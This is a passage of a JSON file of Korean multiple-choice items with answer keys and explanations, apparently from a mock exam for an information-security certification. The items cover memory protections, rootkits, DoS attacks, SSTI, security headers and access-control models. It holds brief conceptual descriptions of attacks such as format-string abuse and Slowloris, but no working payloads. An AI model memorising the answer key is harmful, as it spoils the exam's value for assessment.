      "explanation": "Sticky Bit(권한값 1000, 표기 t)는 /tmp 디렉토리처럼 누구나 쓰기 권한이 있는 공용 디렉토리에서 다른 사용자가 생성한 파일을 타인이 임의로 삭제하거나 이동하지 못하도록 보호합니다."
    },
    {
      "id": "written_r4_q3",
      "exam": 4,
      "exam_name": "4회 필기 고난도 심화 모의고사",
      "subject_id": 1,
      "subject_name": "1과목: 시스템 보안",
      "prompt": "메모리 보호 기법 중 실행 코드 영역(Text Segment)을 제외한 데이터(Data), 스택(Stack), 힙(Heap) 세그먼트에서 CPU 명령어 실행을 하드웨어적으로 원천 차단하는 기술은?",
      "choices": [
        "SafeSEH",
        "ASLR",
        "Stack Shield",
        "DEP / NX",
        "Shadow Stack"
      ],
      "answer": 4,
      "explanation": "DEP/NX(No-Execute) 비트는 메모리 영역 중 코드 영역이 아닌 스택이나 힙에 주입된 악의적인 셸코드(Shellcode)가 CPU에 의해 실행되는 것을 하드웨어(CPU NX 비트) 수준에서 차단합니다."
    },
    {
      "id": "written_r4_q4",
      "exam": 4,
      "exam_name": "4회 필기 고난도 심화 모의고사",
      "subject_id": 1,
      "subject_name": "1과목: 시스템 보안",
      "prompt": "리눅스 시스템 로그 데몬(rsyslog)의 설정 파일(/etc/rsyslog.conf)에서 시설(Facility)과 심각도(Priority)에 따른 로그 처리 문법 중 'authpriv.* /var/log/secure'의 의미로 올바른 것은?",
      "choices": [
        "인증 실패 로그만 /var/log/secure에 기록한다.",
        "인증·보안 관련 모든 레벨 로그를 /var/log/secure에 기록",
        "커널 메시지만 /var/log/secure에 기록한다.",
        "원격 로그 서버로만 전송하고 로컬에는 남기지 않는다.",
        "모든 데몬의 오류 로그를 암호화해 별도 저장한다."
      ],
      "answer": 2,
      "explanation": "authpriv는 SSH, su, sudo 등 개인 인증 및 보안 인가와 관련된 시설(Facility)이며, .*는 디버그부터 이머전시까지 모든 심각도 레벨의 메시지를 지정된 파일(/var/log/secure)에 저장하라는 의미입니다."
    },
    {
      "id": "written_r4_q5",
      "exam": 4,
      "exam_name": "4회 필기 고난도 심화 모의고사",
      "subject_id": 1,
      "subject_name": "1과목: 시스템 보안",
      "prompt": "리눅스/유닉스 환경에서 시스템 침해 후 공격자가 백도어 프로세스나 네트워크 포트를 숨기기 위해 ps, netstat 등의 시스템 명령어를 변조하거나 커널 모듈을 조작하는 악성 소프트웨어는?",
      "choices": [
        "Ransomware (랜섬웨어)",
        "Spyware (스파이웨어)",
        "Worm (웜)",
        "Rootkit (루트킷)",
        "Logic Bomb (논리폭탄)"
      ],
      "answer": 4,
      "explanation": "루트킷(Rootkit)은 관리자(root) 권한 획득 후 자신의 존재(프로세스, 파일, 포트, 로그)를 숨기고 지속적인 백도어 접근을 유지하기 위해 시스템 바이너리나 커널 시스템 콜 테이블을 조작하는 은닉형 악성 도구 모음입니다."
    },
    {
      "id": "written_r4_q6",
      "exam": 4,
      "exam_name": "4회 필기 고난도 심화 모의고사",
      "subject_id": 1,
      "subject_name": "1과목: 시스템 보안",
      "prompt": "윈도우 레지스트리에서 부팅 시 또는 사용자 로그인 시 자동으로 실행되도록 등록된 악성코드를 탐지하기 위해 반드시 점검해야 하는 대표적인 Run 키 경로는?",
      "choices": [
        "HKEY_USERS\\.DEFAULT\\Control Panel",
        "HKEY_LOCAL_MACHINE\\System\\CurrentControlSet\\Services\\EventLog",
        "HKEY_CLASSES_ROOT\\.exe\\shell\\open\\command",
        "HKEY_LOCAL_MACHINE\\Software\\Microsoft\\Windows\\CurrentVersion\\Run",
        "HKEY_CURRENT_CONFIG\\System\\CurrentControlSet\\Control"
      ],
      "answer": 4,
      "explanation": "윈도우에서 자동 실행되는 시작 프로그램 및 지속성(Persistence) 백도어는 주로 HKLM 및 HKCU의 Software\\Microsoft\\Windows\\CurrentVersion\\Run(또는 RunOnce) 키에 등록됩니다."
    },
    {
      "id": "written_r4_q7",
      "exam": 4,
      "exam_name": "4회 필기 고난도 심화 모의고사",
      "subject_id": 1,
      "subject_name": "1과목: 시스템 보안",
      "prompt": "리눅스 crontab 설정에서 매주 월요일 오전 3시 30분에 특정 백업 스크립트(/root/backup.sh)를 정기 실행하도록 지정하는 구문으로 올바른 것은?",
      "choices": [
        "3 30 * * 1 /root/backup.sh",
        "30 3 1 * * /root/backup.sh",
        "* 3 30 * 1 /root/backup.sh",
        "30 3 * * 1 /root/backup.sh",
        "0 3 30 * * /root/backup.sh"
      ],
      "answer": 4,
      "explanation": "crontab 필드 순서는 [분(0-59) 시(0-23) 일(1-31) 월(1-12) 요일(0-7, 1=월요일)]입니다. 따라서 30분, 3시, 매일, 매월, 월요일(1)인 '30 3 * * 1'이 올바릅니다."
    },
    {
      "id": "written_r4_q8",
      "exam": 4,
      "exam_name": "4회 필기 고난도 심화 모의고사",
      "subject_id": 1,
      "subject_name": "1과목: 시스템 보안",
      "prompt": "포맷 스트링(Format String) 취약점이 발생하는 원인과 이를 이용한 공격에 대한 설명으로 가장 올바른 것은?",
      "choices": [
        "입력 버퍼의 크기를 초과하는 데이터를 넣어 리턴 주소를 직접 덮어쓰고 셸코드를 실행하는 공격이다.",
        "난수 생성기의 시드(seed) 값이 고정되어 세션 토큰을 예측할 수 있게 되는 암호학적 취약점이다.",
        "printf(buf)처럼 서식 지정자 없이 사용자 입력을 포맷 인자로 넘길 때 발생하며, %x·%s로 메모리 유출, %n으로 임의 쓰기가 가능하다",
        "동적 할당된 힙 청크의 메타데이터(fd, bk 포인터)를 조작해 임의 주소에 값을 쓰는 공격이다.",
        "커널 권한 상승을 위해 디바이스 드라이버의 IOCTL 인터페이스를 악용해 임의 코드를 실행하는 공격이다."
      ],
      "answer": 3,
      "explanation": "포맷 스트링 취약점은 프로그래머가 서식 문자열(%s 등)을 명시하지 않고 사용자 입력을 직접 printf(input) 형태로 전달할 때 발생하며, 공격자는 %x로 메모리를 유출하거나 %n 지시자로 지정된 메모리 주소에 기록된 바이트 수를 덮어쓸 수 있습니다."
    },
    {
      "id": "written_r4_q9",
      "exam": 4,
      "exam_name": "4회 필기 고난도 심화 모의고사",
      "subject_id": 1,
      "subject_name": "1과목: 시스템 보안",
      "prompt": "유닉스/리눅스 부팅 단계 중 커널이 메모리에 적재된 후 가장 먼저 실행되어 PID 1번을 부여받고 모든 사용자 공간 프로세스의 부모가 되는 초기화 프로세스는?",
      "choices": [
        "swapper (PID 0)",
        "kthreadd (PID 2)",
        "bash",
        "login",
        "init (또는 systemd)"
      ],
      "answer": 5,
      "explanation": "리눅스 부팅 과정에서 커널 초기화 완료 후 사용자 공간(User Space)에서 가장 먼저 구동되는 프로세스는 PID 1번인 init(전통적 SysV) 또는 systemd(현대적 리눅스)입니다."
    },
    {
      "id": "written_r4_q10",
      "exam": 4,
      "exam_name": "4회 필기 고난도 심화 모의고사",
      "subject_id": 1,
      "subject_name": "1과목: 시스템 보안",
      "prompt": "윈도우 운영체제의 BitLocker 기능과 같이 하드웨어 기반으로 암호화 키를 안전하게 보관하고 부팅 무결성을 검증하는 보안 전용 마이크로컨트롤러 칩셋은?",
      "choices": [
        "Secure Boot (부팅 무결성)",
        "Intel SGX (보안 영역)",
        "UEFI (통합 확장 펌웨어)",
        "TPM (Trusted Platform Module)",
        "HSM (Hardware Security Module)"
      ],
      "answer": 4,
      "explanation": "TPM(신뢰 플랫폼 모듈)은 메인보드에 탑재되어 암호키 생성, 저장, 측정(PCR), 하드웨어 기반 부팅 무결성 검증을 수행하는 국제 표준 보안 칩입니다."
    },
    {
      "id": "written_r4_q11",
      "exam": 4,
      "exam_name": "4회 필기 고난도 심화 모의고사",
      "subject_id": 2,
      "subject_name": "2과목: 네트워크 보안",
      "prompt": "TCP SYN Flooding 공격을 방어하기 위해 서버가 SYN 수신 시 백로그 큐(Backlog Queue)에 연결 자원을 할당하지 않고, 연결 정보를 인코딩한 특별한 초기 시퀀스 번호(ISN)를 SYN/ACK 패킷에 담아 응답하는 기법은?",
      "choices": [
        "RST Cookie",
        "TCP Window Scaling",
        "SYN Cookie (SYN 쿠키)",
        "TCP TFO (TCP Fast Open)",
        "Keep-Alive"
      ],
      "answer": 3,
      "explanation": "SYN 쿠키는 서버의 SYN 수신 큐(SYN Backlog) 고갈을 방지하기 위해 클라이언트 IP, 포트, 타임스탬프, 서버 비밀키를 해시하여 SYN/ACK의 Sequence Number로 반환한 후, 최종 ACK가 올 때만 소켓을 생성하는 방어 기법입니다."
    },
    {
      "id": "written_r4_q12",
      "exam": 4,
      "exam_name": "4회 필기 고난도 심화 모의고사",
      "subject_id": 2,
      "subject_name": "2과목: 네트워크 보안",
      "prompt": "스머프(Smurf) 공격과 프래글(Fraggle) 공격이 희생자 호스트를 증폭 공격하기 위해 악용하는 프로토콜의 조합으로 올바른 것은?",
      "choices": [
        "Smurf: ICMP Echo Request, Fraggle: UDP",
        "Smurf: TCP SYN, Fraggle: ICMP",
        "Smurf: ARP, Fraggle: RARP",
        "Smurf: DNS, Fraggle: NTP",
        "Smurf: IGMP, Fraggle: SNMP"
      ],
      "answer": 1,
      "explanation": "Smurf 공격은 출발지를 피해자 IP로 위조한 ICMP Echo Request를 브로드캐스트하여 대량의 ICMP Echo Reply를 유발하며, Fraggle 공격은 이를 UDP Echo(7번) 또는 Chargen(19번) 포트로 수행하는 증폭 공격입니다."
    },
    {
      "id": "written_r4_q13",
      "exam": 4,
      "exam_name": "4회 필기 고난도 심화 모의고사",
      "subject_id": 2,
      "subject_name": "2과목: 네트워크 보안",
      "prompt": "IP 단편화(Fragmentation) 오프셋 값을 고의로 중복되거나 비정상적으로 겹치게(Overlap) 조작하여 수신 시스템이 패킷을 재조합(Reassembly)하는 과정에서 충돌이나 시스템 다운을 유발하는 DoS 공격은?",
      "choices": [
        "Boink Attack",
        "Bonk Attack",
        "TearDrop Attack",
        "Ping of Death",
        "Land Attack"
      ],
      "answer": 3,
      "explanation": "TearDrop 공격은 IP 헤더의 Fragment Offset과 Data Length 값을 의도적으로 중첩되게 조작하여 수신측 OS가 재조합 시 메모리 참조 오류로 크래시를 일으키게 하는 취약점 공격입니다."
    },
    {
      "id": "written_r4_q14",
      "exam": 4,
      "exam_name": "4회 필기 고난도 심화 모의고사",
      "subject_id": 2,
      "subject_name": "2과목: 네트워크 보안",
      "prompt": "HTTP 프로토콜의 특성을 악용한 L7 DoS 공격 중 웹서버로 불완전한 HTTP 헤더(끝을 알리는 빈 줄 \\r\\n\\r\\n 미전송)를 전송하고 비정상적인 추가 헤더를 극도로 느리게 지속 전송하여 서버의 동시 연결 스레드를 고갈시키는 공격은?",
      "choices": [
        "Slow HTTP Read DoS (수신 지연)",
        "Hulk DoS (대량 GET)",
        "Slowloris (Slow HTTP Header DoS)",
        "Slow HTTP POST (R.U.D.Y)",
        "HTTP GET Flooding"
      ],
      "answer": 3,
      "explanation": "Slowloris는 헤더의 마지막 개행(\\r\\n\\r\\n)을 보내지 않고 수십 초 간격으로 더미 헤더(X-a: b\\r\\n)를 찔끔찔끔 보내어 웹서버의 연결 타임아웃을 연장시키며 가용 스레드/프로세스를 모두 잠식하는 공격입니다."
    },
    {
      "id": "written_r4_q15",
      "exam": 4,
      "exam_name": "4회 필기 고난도 심화 모의고사",
      "subject_id": 2,
      "subject_name": "2과목: 네트워크 보안",
      "prompt": "IPSec 통신에서 보안 연계(SA: Security Association)를 동적으로 협상하고 대칭 암호화 키를 안전하게 교환하기 위해 사용하는 핵심 키 관리 프로토콜은?",
      "choices": [
        "ISAKMP 단독",
        "SKEME",
        "IKE",
        "Diffie-Hellman 단독",
        "Oakley"
      ],
      "answer": 3,
      "explanation": "IKE(UDP 500번/4500번)는 ISAKMP 프레임워크와 Oakley 및 SKEME 키 교환 프로토콜을 결합하여 양 종단 간 암호화 알고리즘, 해시 방식, 키 수명 등을 협상하고 SA를 자동 생성하는 표준 프로토콜입니다."
    },
    {
      "id": "written_r4_q16",
      "exam": 4,
      "exam_name": "4회 필기 고난도 심화 모의고사",
      "subject_id": 2,
      "subject_name": "2과목: 네트워크 보안",
      "prompt": "NTP, DNS, SSDP, Memcached 서버와 같이 응답 크기가 요청 크기에 비해 수십 배에서 수만 배 이상 큰 비연결형(UDP) 서비스를 악용하여 표적 시스템에 대량의 트래픽을 집중시키는 DDoS 공격 유형은?",
      "choices": [
        "DRDoS",
        "SYN Flooding",
        "TearDrop",
        "HTTP GET Flooding",
        "Ping of Death"
      ],
      "answer": 1,
      "explanation": "DRDoS(분산 반사 서비스 거부)는 출발지 IP를 피해자 IP로 변조한 후 증폭율이 높은 공개 UDP 서버(반사체)들에 질의를 전송하여 피해자에게 막대한 반사 트래픽이 쏟아지게 만드는 공격입니다."
    },
    {
      "id": "written_r4_q17",
      "exam": 4,
      "exam_name": "4회 필기 고난도 심화 모의고사",
      "subject_id": 2,
      "subject_name": "2과목: 네트워크 보안",
      "prompt": "SSL/TLS 통신에서 클라이언트가 하나의 웹서버 IP 주소에서 여러 개의 독립된 도메인(가상 호스트)과 개별 SSL 인증서를 바인딩하여 안전하게 서비스할 수 있도록 확장한 기술은?",
      "choices": [
        "OCSP Stapling",
        "ALPN (Application-Layer Protocol Negotiation)",
        "SNI (Server Name Indication)",
        "Session Ticket",
        "HSTS"
      ],
      "answer": 3,
      "explanation": "SNI는 클라이언트가 TLS 핸드셰이크의 ClientHello 메시지에 접속하려는 도메인 이름을 포함하여 전송함으로써, 서버가 암호화 핸드셰이크 이전에 적절한 도메인의 SSL 인증서를 제시할 수 있게 하는 확장 규격입니다."
    },
    {
      "id": "written_r4_q18",
      "exam": 4,
      "exam_name": "4회 필기 고난도 심화 모의고사",
      "subject_id": 2,
      "subject_name": "2과목: 네트워크 보안",
      "prompt": "다음 중 침입방지시스템(IPS)과 침입탐지시스템(IDS)의 가장 결정적인 차이점에 대한 설명으로 올바른 것은?",
      "choices": [
        "IDS는 미러링으로 감시해 알람에 주력하고, IPS는 인라인에서 탐지 즉시 차단한다",
        "IDS는 시그니처 기반이고, IPS는 이상 탐지 기반이다.",
        "IDS는 하드웨어 장비이고, IPS는 소프트웨어 프로그램이다.",
        "IPS는 암호화된 트래픽을 복호화하지 못해 탐지가 불가능하다.",
        "IDS는 L7 트래픽만 보고, IPS는 L3 트래픽만 본다."
      ],
      "answer": 1,
      "explanation": "IDS는 스위치 미러(SPAN) 포트를 통해 패킷 사본을 분석하므로 실시간 차단 능력이 제한적인 반면, IPS는 네트워크 인라인(In-Line) 상에 물리적으로 직렬 연결되어 악성 패킷을 즉각 폐기(Drop)할 수 있습니다."
    },
    {
      "id": "written_r4_q19",
      "exam": 4,
      "exam_name": "4회 필기 고난도 심화 모의고사",
      "subject_id": 2,
      "subject_name": "2과목: 네트워크 보안",
      "prompt": "가상사설망(VPN) 프로토콜 중 OSI 7계층 중 2계층(데이터링크 계층)에서 터널링을 수행하며, 마이크로소프트와 시스코의 기술이 결합되어 IPsec과 함께 자주 사용되는 프로토콜은?",
      "choices": [
        "WireGuard",
        "PPTP",
        "L2TP",
        "SSL VPN",
        "IPSec"
      ],
      "answer": 3,
      "explanation": "L2TP(RFC 2661)는 2계층 터널링 프로토콜로 시스코의 L2F와 MS의 PPTP를 결합한 규격입니다. 자체 암호화 기능이 없으므로 통상 IPSec(L2TP/IPSec)과 결합하여 기밀성을 보장합니다."
    },
    {
      "id": "written_r4_q20",
      "exam": 4,
      "exam_name": "4회 필기 고난도 심화 모의고사",
      "subject_id": 2,
      "subject_name": "2과목: 네트워크 보안",
      "prompt": "방화벽의 구축 형태 중 외부 네트워크와 내부 사설망 사이에 양쪽 네트워크와 격리된 완충 지대(DMZ)를 형성하고, 외부 공개 서버(웹, 메일, DNS)들을 배치하는 구성 방식은?",
      "choices": [
        "스크린드 서브넷 게이트웨이 (Screened Subnet)",
        "듀얼 홈드 게이트웨이 (Dual-Homed)",
        "베스천 호스트 단독 구성",
        "스크리닝 라우터 (Screening Router)",
        "스크린드 호스트 게이트웨이 (Screened Host)"
      ],
      "answer": 1,
      "explanation": "스크린드 서브넷 게이트웨이는 외부 방화벽과 내부 방화벽 사이에 DMZ(완충 지대) 서브넷을 구축하여 공개 서버 침해 시에도 내부 사설망으로의 직접 침투를 차단하는 가장 안전하고 표준적인 방화벽 구성입니다."
    },
    {
      "id": "written_r4_q21",
      "exam": 4,
      "exam_name": "4회 필기 고난도 심화 모의고사",
      "subject_id": 3,
      "subject_name": "3과목: 애플리케이션 보안",
      "prompt": "웹 브라우저의 보안 헤더 중 웹사이트가 HTTPS 프로토콜로만 안전하게 접속되도록 강제하고, 사용자의 평문(HTTP) 접속 시도를 브라우저 내부에서 강제로 HTTPS로 리다이렉트하는 헤더는?",
      "choices": [
        "X-Content-Type-Options",
        "Content-Security-Policy (CSP)",
        "Access-Control-Allow-Origin",
        "Strict-Transport-Security (HSTS)",
        "X-Frame-Options"
      ],
      "answer": 4,
      "explanation": "HSTS(Strict-Transport-Security) 헤더는 브라우저에게 일정 기간 동안(max-age) 해당 도메인에 접근할 때 평문 HTTP 연결을 일절 시도하지 말고 무조건 HTTPS로만 통신하도록 강제하여 SSL Stripping 공격을 방어합니다."
    },
    {
      "id": "written_r4_q22",
      "exam": 4,
      "exam_name": "4회 필기 고난도 심화 모의고사",
      "subject_id": 3,
      "subject_name": "3과목: 애플리케이션 보안",
      "prompt": "웹 브라우저에서 실행될 수 있는 자바스크립트, CSS, 이미지 등의 신뢰할 수 있는 출처(Origin)를 서버가 HTTP 응답 헤더로 명시하여 XSS 공격 및 데이터 인젝션을 원천 차단하는 표준 보안 헤더는?",
      "choices": [
        "Content-Security-Policy",
        "Referrer-Policy",
        "X-XSS-Protection",
        "Permissions-Policy",
        "X-Frame-Options"
      ],
      "answer": 1,
      "explanation": "CSP(Content Security Policy)는 웹 페이지에서 로드할 수 있는 스크립트 출처(script-src), 스타일(style-src) 등을 화이트리스트로 제한하고 인라인 스크립트 실행을 금지하여 XSS를 강력하게 방어합니다."
    },
    {
      "id": "written_r4_q23",
      "exam": 4,
      "exam_name": "4회 필기 고난도 심화 모의고사",
      "subject_id": 3,
      "subject_name": "3과목: 애플리케이션 보안",
      "prompt": "클릭재킹(Clickjacking / UI Redressing) 공격을 방어하기 위해 웹 페이지가 다른 사이트의 <frame>, <iframe>, <object> 내에 삽입되어 렌더링되는 것을 방지하는 HTTP 헤더와 설정값으로 가장 적절한 것은?",
      "choices": [
        "Cache-Control: no-cache",
        "Access-Control-Allow-Credentials: true",
        "Content-Type: text/html",
        "X-Content-Type-Options: nosniff",
        "X-Frame-Options: DENY"
      ],
      "answer": 5,
      "explanation": "X-Frame-Options 헤더를 DENY(어디서도 프레임 삽입 불가) 또는 SAMEORIGIN(동일 출처에서만 허용)으로 지정하면 투명한 iframe을 이용한 클릭재킹을 방어할 수 있습니다."
    },
    {
      "id": "written_r4_q24",
      "exam": 4,
      "exam_name": "4회 필기 고난도 심화 모의고사",
      "subject_id": 3,
      "subject_name": "3과목: 애플리케이션 보안",
      "prompt": "서버 측 템플릿 엔진(Jinja2, Thymeleaf, Freemarker 등)에 사용자의 악의적인 입력값이 검증 없이 전달되어 서버 측에서 임의 파이썬/자바 코드가 원격으로 실행되는 취약점은?",
      "choices": [
        "IDOR (Insecure Direct Object Reference)",
        "Open Redirect (오픈 리다이렉트)",
        "SSTI (Server-Side Template Injection)",
        "XSS (크로스사이트 스크립팅)",
        "CSRF (사이트 간 요청 위조)"
      ],
      "answer": 3,
      "explanation": "SSTI(서버 사이드 템플릿 인젝션)는 {{7*7}}과 같은 템플릿 표현식이 서버 측에서 평가되어 최종적으로 원격 코드 실행(RCE)으로 이어지는 고위험 취약점입니다."
    },
    {
      "id": "written_r4_q25",
      "exam": 4,
      "exam_name": "4회 필기 고난도 심화 모의고사",
      "subject_id": 3,
      "subject_name": "3과목: 애플리케이션 보안",
      "prompt": "자바(Java) 시큐어코딩에서 파일 다운로드 취약점(경로 조작 / Directory Traversal)을 방어하기 위해 사용하는 안전한 경로 정규화 및 검증 메서드는?",
      "choices": [
        "String.replace(\"../\", \"\")를 1회 치환하는 방식",
        "File.getCanonicalPath()와 허용 루트 startsWith 검증",
        "File.getName()으로 파일명만 확인",
        "URLEncoder.encode()로 인코딩만 수행",
        "File.getAbsolutePath() 단독 사용"
      ],
      "answer": 2,
      "explanation": "단순 문자열 치환(..././)은 우회될 수 있으므로, getCanonicalPath()를 사용하여 파일 시스템의 절대 정규 경로를 구한 후, 허용된 루트 디렉토리 경로로 시작하는지(startsWith) 엄격히 검증해야 합니다."
    },
    {
      "id": "written_r4_q26",
      "exam": 4,
      "exam_name": "4회 필기 고난도 심화 모의고사",
      "subject_id": 3,
      "subject_name": "3과목: 애플리케이션 보안",
      "prompt": "웹 애플리케이션의 인증 및 인가에 널리 사용되는 JWT(JSON Web Token)의 3대 구성 요소로 올바르게 나열된 것은?",
      "choices": [
        "Issuer, Subject, Key",
        "Header, Payload, Signature",
        "Metadata, Claims, Certificate",
        "Header, Body, Hash",
        "Alg, Claims, MAC"
      ],
      "answer": 2,
      "explanation": "JWT는 마침표(.)로 구분되는 Header(알고리즘 및 토큰 타입), Payload(클레임/사용자 데이터), Signature(비밀키로 서명된 무결성 검증값) 3단계 구조로 구성됩니다."
    },
    {
      "id": "written_r4_q27",
      "exam": 4,
      "exam_name": "4회 필기 고난도 심화 모의고사",
      "subject_id": 3,
      "subject_name": "3과목: 애플리케이션 보안",
      "prompt": "웹 세션 하이재킹(Session Hijacking) 공격 중 공격자가 사전에 발급받은 세션 ID를 희생자에게 주입한 후, 희생자가 해당 세션 ID로 로그인하면 공격자가 그 세션 권한을 획득하는 공격은?",
      "choices": [
        "Session Fixation",
        "Session Prediction",
        "Cross-Site Scripting",
        "Session Sniffing",
        "Brute Force"
      ],
      "answer": 1,
      "explanation": "세션 고정(Session Fixation) 공격은 로그인 전 발급된 세션 ID를 로그인 성공 후에도 재사용할 때 발생하므로, 로그인 성공 시 반드시 기존 세션을 파기하고 새로운 세션 ID를 재생성(session.invalidate)해야 합니다."
    },
    {
      "id": "written_r4_q28",
      "exam": 4,
      "exam_name": "4회 필기 고난도 심화 모의고사",
      "subject_id": 3,
      "subject_name": "3과목: 애플리케이션 보안",
      "prompt": "데이터베이스 보안에서 추론(Inference) 공격을 방지하기 위한 보안 통제 기법에 해당하지 않는 것은?",
      "choices": [
        "다중 레벨 보안(MLS) 기반의 뷰(View) 분리",
        "데이터 교란(Perturbation) 및 난수 노이즈 추가",
        "동일 쿼리의 무제한 반복 실행 허용 및 응답 시간 단축",
        "사용자별 누적 질의 감사 로그 추적",
        "쿼리 결과의 소규모 셀(Small Cell) 억제 (데이터 수가 적을 때 결과 은닉)"
      ],
      "answer": 3,
      "explanation": "추론 공격은 비인가자가 여러 합법적 통계 질의를 조합하여 민감한 개인 정보를 유추하는 것이므로, 소규모 집합 결과 은닉, 노이즈 추가, 감사 추적이 필요합니다. 무제한 질의 허용은 추론 공격을 용이하게 만듭니다."
    },
    {
      "id": "written_r4_q29",
      "exam": 4,
      "exam_name": "4회 필기 고난도 심화 모의고사",
      "subject_id": 3,
      "subject_name": "3과목: 애플리케이션 보안",
      "prompt": "이메일 보안 표준 중 송신자의 개인키로 메일 본문과 첨부파일에 디지털 서명을 첨부하고, 수신자의 공개키로 암호화하여 기밀성, 무결성, 인증, 부인방지를 제공하는 표준은?",
      "choices": [
        "SPF",
        "POP3",
        "IMAP4",
        "S/MIME",
        "SMTP"
      ],
      "answer": 4,
      "explanation": "S/MIME은 X.509 공개키 인증서를 기반으로 MIME 데이터에 암호화 및 디지털 서명을 적용하여 이메일의 4대 보안 목표(기밀성, 무결성, 인증, 부인방지)를 모두 제공하는 IETF 표준입니다."
    },
    {
      "id": "written_r4_q30",
      "exam": 4,
      "exam_name": "4회 필기 고난도 심화 모의고사",
      "subject_id": 3,
      "subject_name": "3과목: 애플리케이션 보안",
      "prompt": "Nginx 웹서버 설정에서 HTTP 응답 헤더에 Nginx의 상세 버전 정보(예: nginx/1.18.0)가 노출되지 않도록 차단하는 지시자는?",
      "choices": [
        "ServerTokens Prod;",
        "expose_php off;",
        "hide_server_version on;",
        "server_tokens off;",
        "version_display off;"
      ],
      "answer": 4,
      "explanation": "Nginx에서는 nginx.conf의 http 블록에 'server_tokens off;'를 설정하면 Server 응답 헤더에서 세부 버전 번호가 제거되고 'Server: nginx'만 노출됩니다. (ServerTokens Prod는 Apache 지시자)"
    },
    {
      "id": "written_r4_q31",
      "exam": 4,
      "exam_name": "4회 필기 고난도 심화 모의고사",
      "subject_id": 4,
      "subject_name": "4과목: 정보보안 일반",
      "prompt": "RSA 공개키 암호 알고리즘의 안전성 기반이 되는 수학적 난제와 타원곡선 암호(ECC)의 안전성 기반이 되는 수학적 난제의 조합으로 올바른 것은?",
      "choices": [
        "RSA: 양자 얽힘 / ECC: 해시 충돌",
        "RSA: 합동식 난제 / ECC: 모듈러 거듭제곱 난제",
        "RSA: 배낭 문제(Knapsack) / ECC: 격자 난제(Lattice)",
        "RSA: 이산대수 난제 / ECC: 소인수분해 난제",
        "RSA: 큰 정수의 소인수분해 난제 / ECC: 타원곡선 이산대수 난제(ECDLP)"
      ],
      "answer": 5,
      "explanation": "RSA는 두 개의 매우 큰 소수의 곱을 소인수분해하는 수학적 어려움에 기반하고, ECC는 타원곡선 군 위에서의 이산대수 문제(ECDLP)의 난해성에 기반하여 256비트 키로도 RSA 3072비트 급의 보안성을 제공합니다."
    },
    {
      "id": "written_r4_q32",
      "exam": 4,
      "exam_name": "4회 필기 고난도 심화 모의고사",
      "subject_id": 4,
      "subject_name": "4과목: 정보보안 일반",
      "prompt": "대한민국 국가 표준 블록 암호 알고리즘 중 1999년 KISA가 개발한 Feistel 구조의 128비트 블록 암호 알고리즘은?",
      "choices": [
        "HIGHT",
        "ARIA",
        "LEA",
        "SEED",
        "DES"
      ],
      "answer": 4,
      "explanation": "SEED는 1999년 한국인터넷진흥원(KISA)과 전자통신연구원(ETRI)이 개발한 128비트 블록, 128비트 키 크기의 Feistel 구조 국가 표준 암호 알고리즘입니다. (ARIA는 2004년 개발된 SPN 구조)"
    },
    {
      "id": "written_r4_q33",
      "exam": 4,
      "exam_name": "4회 필기 고난도 심화 모의고사",
      "subject_id": 4,
      "subject_name": "4과목: 정보보안 일반",
      "prompt": "블록 암호 운용 모드 중 카운터(Counter) 값을 블록 암호화한 후 평문 블록과 XOR하여 암호문을 생성하며, 1비트 에러가 다른 블록으로 전파되지 않고 병렬 처리가 가능한 모드는?",
      "choices": [
        "ECB 모드",
        "CFB 모드",
        "CTR 모드",
        "CBC 모드",
        "OFB 모드"
      ],
      "answer": 3,
      "explanation": "CTR 모드는 카운터를 암호화한 키 스트림을 평문과 XOR하므로 스트림 암호처럼 동작하며, 블록 간 종속성이 없어 완전한 병렬 처리가 가능하고 에러 전파가 발생하지 않습니다."
    },
    {
      "id": "written_r4_q34",
      "exam": 4,
      "exam_name": "4회 필기 고난도 심화 모의고사",
      "subject_id": 4,
      "subject_name": "4과목: 정보보안 일반",
      "prompt": "비바(Biba) 무결성 모델의 두 가지 핵심 접근 통제 원칙으로 올바르게 짝지어진 것은?",
      "choices": [
        "단순 보안 규칙(No Read Up) / *-보안 규칙(No Write Down)",
        "No Read Up / No Write Up (기밀성 규칙)",
        "자유로운 읽기 허용 / 엄격한 쓰기 통제",
        "단순 무결성(No Read Down) / *-무결성(No Write Up)",
        "No Read Down / No Write Down (모두 금지)"
      ],
      "answer": 4,
      "explanation": "비바(Biba) 모델은 무결성을 보호하기 위해 설계되었으며, 하위 무결성 등급의 데이터를 읽을 수 없고(No Read Down, 오염 방지), 상위 무결성 등급으로 데이터를 쓸 수 없는(No Write Up) 규칙을 적용합니다."
    },
    {
      "id": "written_r4_q35",
      "exam": 4,
      "exam_name": "4회 필기 고난도 심화 모의고사",
      "subject_id": 4,
      "subject_name": "4과목: 정보보안 일반",
      "prompt": "접근 통제 보안 정책 중 중앙 관리자가 시스템의 모든 자원과 사용자에 대해 사전에 정의된 규칙(Rule)이나 역할(Role)에 따라 일괄적으로 접근 권한을 결정하며, 개별 소유자가 권한을 변경할 수 없는 정책은?",
      "choices": [
        "신원 기반 접근 통제 (IBAC)",
        "사용자 정의 접근 통제 (UDAC)",
        "임의적 접근 통제 (DAC, 소유자 결정)",
        "접근 제어 목록 (ACL 단독으로 운영)",
        "강제적 접근 통제 (MAC)"
      ],
      "answer": 5,
      "explanation": "강제적 접근 통제(MAC)는 보안 레이블과 관리자 보안 정책에 의해 시스템이 접근을 강제하며, 파일 소유자라 할지라도 임의로 접근 권한을 부여하거나 변경할 수 없습니다."
    },
    {
      "id": "written_r4_q36",
      "exam": 4,
      "exam_name": "4회 필기 고난도 심화 모의고사",
      "subject_id": 4,
      "subject_name": "4과목: 정보보안 일반",
      "prompt": "비즈니스 연속성 계획(BCP) 수립 시 업무 중단 시점부터 업무가 정상 수준으로 복구되기까지 허용되는 최대 시간을 의미하는 지표는?",
      "choices": [
        "BIA (Business Impact Analysis)",
        "MTTR (Mean Time to Repair)",
        "RTO (Recovery Time Objective / 복구 목표 시간)",
        "MTBF (Mean Time Between Failures)",
        "RPO (Recovery Point Objective / 복구 목표 시점)"
      ],
      "answer": 3,
      "explanation": "RTO(복구 목표 시간)는 재해 발생 후 비즈니스 기능이 복구되어 재개될 때까지 허용되는 최대 시간 한계이며, RPO(복구 목표 시점)는 복구 시 허용 가능한 데이터 손실 허용 시점을 뜻합니다."
    },
    {
      "id": "written_r4_q37",
      "exam": 4,
      "exam_name": "4회 필기 고난도 심화 모의고사",
      "subject_id": 4,
      "subject_name": "4과목: 정보보안 일반",
